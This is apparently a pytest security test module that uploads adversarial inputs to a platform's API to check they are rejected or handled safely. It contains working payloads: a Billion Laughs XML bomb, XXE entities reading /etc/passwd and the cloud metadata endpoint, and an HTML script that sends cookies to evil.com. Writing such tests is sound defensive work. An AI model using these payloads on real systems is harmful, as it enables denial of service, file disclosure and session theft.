"""
Payload Bombs — XML bombs, YAML bombs, and decompression bombs.

Tests that the platform handles adversarial data formats that can
cause exponential resource consumption (Billion Laughs, zip bombs, etc.).
"""

import pytest

pytestmark = pytest.mark.security


class TestXMLBombs:
    """XML-based attacks via document upload."""

    def test_billion_laughs_xml(self, client, admin_headers):
        """Billion Laughs (XML bomb) should not exhaust memory."""
        xml_bomb = b"""<?xml version="1.0"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
  <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
  <!ENTITY lol5 "&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;">
]>
<data>&lol5;</data>"""
        resp = client.post(
            "/api/documents",
            files={"file": ("bomb.xml", xml_bomb, "application/xml")},
            headers=admin_headers,
        )
        # Should be rejected or handled safely
        assert resp.status_code in (200, 201, 400, 422), \
            f"XML bomb response: {resp.status_code}"

    def test_xxe_external_entity(self, client, admin_headers):
        """XML External Entity (XXE) should not read local files."""
        xxe_payload = b"""<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<data>&xxe;</data>"""
        resp = client.post(
            "/api/documents",
            files={"file": ("xxe.xml", xxe_payload, "application/xml")},
            headers=admin_headers,
        )
        assert resp.status_code in (200, 201, 400, 403, 413, 415, 422), \
            f"XXE upload response: {resp.status_code}"
        if resp.status_code in (200, 201):
            # If accepted, verify /etc/passwd content is not in any response
            body = resp.text.lower()
            assert "root:" not in body, "XXE read /etc/passwd!"

    def test_xxe_ssrf(self, client, admin_headers):
        """XXE should not be able to make network requests."""
        xxe_ssrf = b"""<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<data>&xxe;</data>"""
        resp = client.post(
            "/api/documents",
            files={"file": ("xxe_ssrf.xml", xxe_ssrf, "application/xml")},
            headers=admin_headers,
        )
        # Should be rejected or processed safely
        assert resp.status_code in (200, 201, 400, 422)


class TestJSONBombs:
    """JSON-based resource exhaustion."""

    def test_json_bomb_deep_nesting(self, client, admin_headers):
        """Extremely deep JSON nesting should be handled."""
        # Build 1000-level deep JSON
        inner = '{"message":"test"}'
        for _ in range(1000):
            inner = '{"a":' + inner + '}'
        resp = client.post(
            "/api/chat",
            content=inner.encode(),
            headers={**admin_headers, "Content-Type": "application/json"},
        )
        # 403: a WAF or proxy blocking the request is also a rejection.
        assert resp.status_code in (400, 403, 413, 422)

    def test_json_bomb_wide_keys(self, client, admin_headers):
        """JSON with extremely long keys should be handled."""
        import json
        payload = json.dumps({
            "A" * 100000: "value",
            "message": "test",
        })
        resp = client.post(
            "/api/chat",
            content=payload.encode(),
            headers={**admin_headers, "Content-Type": "application/json"},
        )
        assert resp.status_code in (200, 400, 413, 422, 502)

    def test_json_number_overflow(self, client, admin_headers):
        """Extremely large numbers should not cause overflow."""
        resp = client.post("/api/chat", json={
            "message": "test",
            "count": 10 ** 308,  # Near float max
        }, headers=admin_headers)
        assert resp.status_code in (200, 400, 422, 502)


class TestUploadBombs:
    """Adversarial file upload patterns."""

    def test_polyglot_file_pdf_js(self, client, admin_headers):
        """Polyglot file (valid as both PDF and JS) should be handled."""
        # Minimal PDF header that also contains JS
        polyglot = b"%PDF-1.4\n<script>alert('xss')</script>\n%%EOF"
        resp = client.post(
            "/api/documents",
            files={"file": ("polyglot.pdf", polyglot, "application/pdf")},
            headers=admin_headers,
        )
        assert resp.status_code in (200, 201, 400, 422)

    def test_svg_with_script(self, client, admin_headers):
        """SVG files containing JavaScript should be rejected."""
        svg_xss = b"""<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg">
  <script>alert('XSS')</script>
</svg>"""
        resp = client.post(
            "/api/documents",
            files={"file": ("evil.svg", svg_xss, "image/svg+xml")},
            headers=admin_headers,
        )
        # SVG is not in allowed extensions list — should be rejected
        assert resp.status_code == 400

    def test_html_file_with_script(self, client, admin_headers):
        """HTML files with script tags — platform accepts .html but should sanitize."""
        html_payload = b"""<html>
<body>
<script>document.location='http://evil.com/steal?cookie='+document.cookie</script>
<p>Normal content about CMMC compliance.</p>
</body>
</html>"""
        resp = client.post(
            "/api/documents",
            files={"file": ("page.html", html_payload, "text/html")},
            headers=admin_headers,
        )
        # HTML is in allowed list — may succeed or be blocked by PII check
        assert resp.status_code in (200, 201, 400, 422)
